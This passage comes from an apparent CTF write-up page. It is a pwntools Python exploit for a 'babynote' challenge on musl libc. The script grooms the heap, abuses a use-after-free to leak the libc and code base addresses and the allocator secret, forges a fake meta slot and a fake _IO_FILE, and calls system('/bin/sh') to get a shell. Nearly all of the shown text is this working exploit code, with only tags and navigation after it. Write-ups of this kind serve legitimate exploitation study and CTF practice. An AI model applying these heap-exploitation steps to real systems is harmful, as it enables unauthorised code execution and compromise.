p_sl      = lambda x, y : p.sendlineafter(y, str(x) if not isinstance(x, bytes) else x)
p_s       = lambda x, y : p.sendafter(y, str(x) if not isinstance(x, bytes) else x)
libc_sym  = lambda x : libc.symbols[x]
libc_symp = lambda x : p64(libc.symbols[x])

libc_os = lambda x : libc.address + x
code_os = lambda x : code + x

# ~ remote("123.60.76.240:60001")
p = process("./babynote")

def add(name, note):
    p_sl(1, "option:")
    p_sl(len(name), "name size:")
    p_s(name, "name:")
    p_sl(len(note), "note size:")
    p_s(note, "note content:")

def delete(name):
    p_sl(3, "option:")
    p_sl(len(name), "name size:")
    p_s(name, "name:")

def find(name):
    p_sl(2, "option:")
    p_sl(len(name), "name size:")
    p_s(name, "name:")

def forget():
    p_sl(4, "option:")

def unhex(a):
    addr = b''
    for i in range(8):
        addr = a[i*2:i*2+2] +  addr
    return int(addr, 16)

## 1. fengshui
for i in range(10-1):
    add('M0', 'M0')
forget()
add("UAF", 'A'*0x28)

for i in range(10-1):
    add('M1', 'M1')
for i in range(10):
    add('M2', 'M2')
delete("UAF")

## 2. leak libcbase, codebase
add('X', 'XXXX')

find("UAF")

p.recvuntil("0x28:")
x = p.recv(0x28*2)
libc.address = unhex(x[:8*2]) - 0xb7c20
info("libcbase: 0x%lx", libc.address)
code = unhex(x[-8*2:]) - 0x4a00
info("codebase: 0x%lx", code)

## 3. leak secret
UAF_name_addr = code_os(0x4d60)
secret_addr   = libc_os(0xb4ac0)
note = flat([UAF_name_addr, secret_addr, 3, 8, 0])
find(note)

find('UAF')

p.recvuntil("0x8:")
secret = unhex(p.recv(16))
info("secret: 0x%lx", secret)

## 4. prepare for exploit
delete('M1')
delete('M1')

## 5. construct fake slot
page_addr = libc_os(-0x9000) + 0x6000
# ~ page_addr = libc_os(-0x9000) # no ASLR
fake_file_addr = code_os(0x4a40)
ofl_head_addr  = libc_os(0xb6e48)

fm = META_struct()
fm.prev = ofl_head_addr-8
fm.next = fake_file_addr
fm.mem  = page_addr+0x30
fm.freeable = 1
fm.maplen   = 1

fake_slot = flat({
  0    : secret,
  0x8  : bytes(fm),
  0x30 : page_addr+0x8,
  0x38 : 0,
}, filler=b'\x00')
payload = (0xfe0 * b'\x00' + fake_slot).ljust(0x1200, b'\x00')
add('fake_slot', payload)

## 6. trigger dequeue
XXXX_name_addr = libc_os(0xb7c30)
payload = flat([XXXX_name_addr, page_addr+0x40, 4, 8, 0])
add("UAF_note", payload)

delete('XXXX')

## 7. construct fake _IO_FILE
system = libc_sym('system')

fake_file = flat({
    0    : b"/bin/sh\x00",
    0x28 : 0xdeadbeef,
    0x38 : 0xcafebabe,
    0x48 : system
}, filler=b'\x00')
add('fake_file', fake_file)

## 8. getshell

p.sendline("5")

p.interactive()
```

**Tags:**

[Chs-Only](/tags/chs-only),
[Heap Pwn](/tags/heap-pwn),
[Musl-libc](/tags/musl-libc),
[Writeup](/tags/writeup)

**Categories:**

[Writeup](/categories/writeup)

**Updated:** April 23, 2022

[Previous](/2022/03/17/jnu-ist-interview-q-and-a/ "信息科学技术学院朋辈分享会 Q & A
")
[Next](#)

#### Comments
